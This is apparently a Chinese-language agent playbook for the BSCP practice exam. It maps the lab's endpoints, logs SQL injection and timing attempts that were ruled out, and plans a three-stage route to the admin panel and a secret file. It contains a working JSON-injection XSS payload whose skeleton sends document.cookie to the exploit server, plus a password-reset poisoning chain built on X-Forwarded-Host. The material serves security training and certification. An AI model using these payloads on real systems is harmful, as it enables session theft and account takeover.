---
name: bscp-exam-playbook
description: BSCP 练习考场2（examapps）战斗手册。攻击面地图（博客站+搜索框/Login/forgotpassword/filtered_search/admin_panel）、十五轮实证证伪台账、三阶段路线方法论（SQLi UNION 提凭据优先/重置投毒备选）、知识纪律。考试交战规划必读。
---

# BSCP 练习考场 2 战斗手册

## 三阶段与判定标准（官方 hints 原文要点）

- Stage 1: 获取**任一用户账号**的访问权（不要求 administrator；SQLi 真提取凭据并登录才算数）
- Stage 2: 用该账号进入 /admin_panel 管理界面（提权或攻破 administrator）
- Stage 3: 用管理功能读服务器文件 /home/carlos/secret，POST /submitSolution（body: answer=<内容>）提交
- 受害用户用 Chromium；服务器出站只允许 Collaborator 与集成 exploit server 回连
- 所有表名、列名、本地文件名都可轻易猜到，手工提取凭据/令牌只需几分钟
- 三阶段按序推进：没拿到用户账号前打 admin 是浪费时间

## 攻击面地图（跨实例结构不变；实例地址见种子）

- `GET /` —— 首页 = 博客文章列表 + 搜索表单（action=/，GET，字段 `find`）。**真查询端点是 `/search_results?find=`**（searchResults.js 转发，JSON 返回且被 eval——JSON 注入 XSS 原语，见 Stage 1 节）
- `/post?postId=N` —— 博客帖详情页（实测无评论表单）
- `/Login`（小写 /login 同页）—— POST csrf+username+password；**参数化已实证，勿再打 SQLi**
- `/forgotpassword` —— POST csrf+username（单字段同时接受用户名或邮箱）；对陌生输入返通用防枚举响应 "Please check your email for a reset password link."
- `/filtered_search` —— "Advanced search" 导航真身；**未登录 302 跳 /login（认证后功能）**——拿到用户账号后必查，Stage 2 的提权向量大概率在此
- `/my-account` —— 未登录 302；登录后 200
- `/admin_panel` —— 非 administrator 401 "Admin interface only available if logged in as an administrator"
- `/analytics` —— **遥测端点（200 空响应），不是应用页面**——勿当攻击面
- 集成 exploit server —— /email 邮件客户端（注意路径是 /email 不是 /email-client）、/exploit 文件托管、Access log 令牌回收

## 证伪台账（多实例实证，勿再重探——重探即浪费窗口）

1. /login SQLi：五载荷（' OR 1=1-- 等）统一 "Invalid username or password"，参数化查询
2. /login time-blind：固有 bcrypt 基线 1.84-2.67s 淹没任何注入时延，5 次武器校准零净延迟
3. 注册面：24+ 路径变体 GET+POST 双 404、exploit server 托管表单 POST 向量死、dir-scan 6000 字典无命中——应用无注册端点
4. administrator 重置：其邮箱不投递到 exploit server /email 客户端（4 次查收全空）
5. 陌生地址重置：通用响应且无投递（防枚举）
6. /email-client 是 404，真路径是 /email

## Stage 1 路线方法论（按优先级；验证结论以种子为准）

**主控已验证原语（2026-11-30 实测，跨实例结构不变）**：

1. **搜索端点真身 = `GET /search_results?find=<词>`**（JSON 返回，首页表单的 find 参数由 searchResults.js 原样转发）。**已验证 JSON 注入 XSS 原语**：searchTerm 值**不加任何转义**直接嵌进 JSON（`"` 原样通过），而客户端 JS 用 `eval('var searchResultsObj = ' + responseText)` 吃响应——载荷 `"};//<JS 代码>//` 即可在受害者 Chromium 的 eval 上下文执行任意脚本（证据：`find="};//testbreak` → 响应 `{"results":[],"searchTerm":""};//testbreak"}`）。偷会话载荷骨架：`"};//fetch('https://<exploit-server 域>/x/'+document.cookie);//`
2. **find 参数的 SQLi 已被基本证伪**：经典布尔/UNION 载荷（`' OR 1=1--` / `' UNION SELECT NULL--` ×4 列 / users 表提取）全部 0 结果；唯一异常：裸 `'` 返回全量 10 帖（成因未明，勿围绕它铺链）
3. **投递通道现状**：帖子页无评论表单（无存储 XSS 位）；XSS 原语需要投递链——候选是邮件链（见重置投毒），受害者只点邮件里的链接

**待验证路线（单发验证后再铺链）**：

- **密码重置投毒**：POST /forgotpassword（csrf+username）带头 `X-Forwarded-Host: <exploit-server 域>` → 重置链接域名被改写指向 exploit server → 受害者点链接 → token 进 Access log → 提取 token → 在 lab 域用 token 重置受害者密码 → 登录 = Stage 1。注意：受害者邮箱不落在 /email 客户端（administrator 已证不投递），但**点击行为本身**会把 token 送进我们控制的 Access log——投毒的价值在点击不在收件
- **XSS + 投毒组合**：投毒链接若不便直接拿 token，可让 exploit server 托管一页（responseFile=/exploit）重定向到 `https://lab/?find=<XSS 载荷>` → 受害者 Chromium 触发 XSS → 会话上 exploit server → 冒充受害者访问 /my-account = Stage 1

## Stage 2 → 3 接续

- Stage 1 凭据登录后先访问 /filtered_search（认证后的高级搜索）——它是唯一登录才可见的功能面，提权向量优先在此找（SQLi/XSS/越权参数）
- 目标是 administrator 会话或提权入口，401 的 /admin_panel 是判定探针
- Stage 3：管理面板找文件读取类功能（预览/下载 path 参数，或删除用户弹文件对话框）读 /home/carlos/secret，原文词面提交，禁模板改写

## 知识纪律（BUG-23 教训，最高优先级元规则）

- **未验证的断言不是事实**：worker 的"应该/想必/已成功"叙事在证据落盘前一律当假设处理
- 种子/黑板里的路线若标注"已验证"，必带证据文件名与时间戳；否则先单发验证再铺链
- 一次证伪胜过三次乐观重试：路线死了立即换路，勿在死路上烧重派预算
- 意外响应当场对照攻击面地图重新归类，勿按旧计划惯性推进
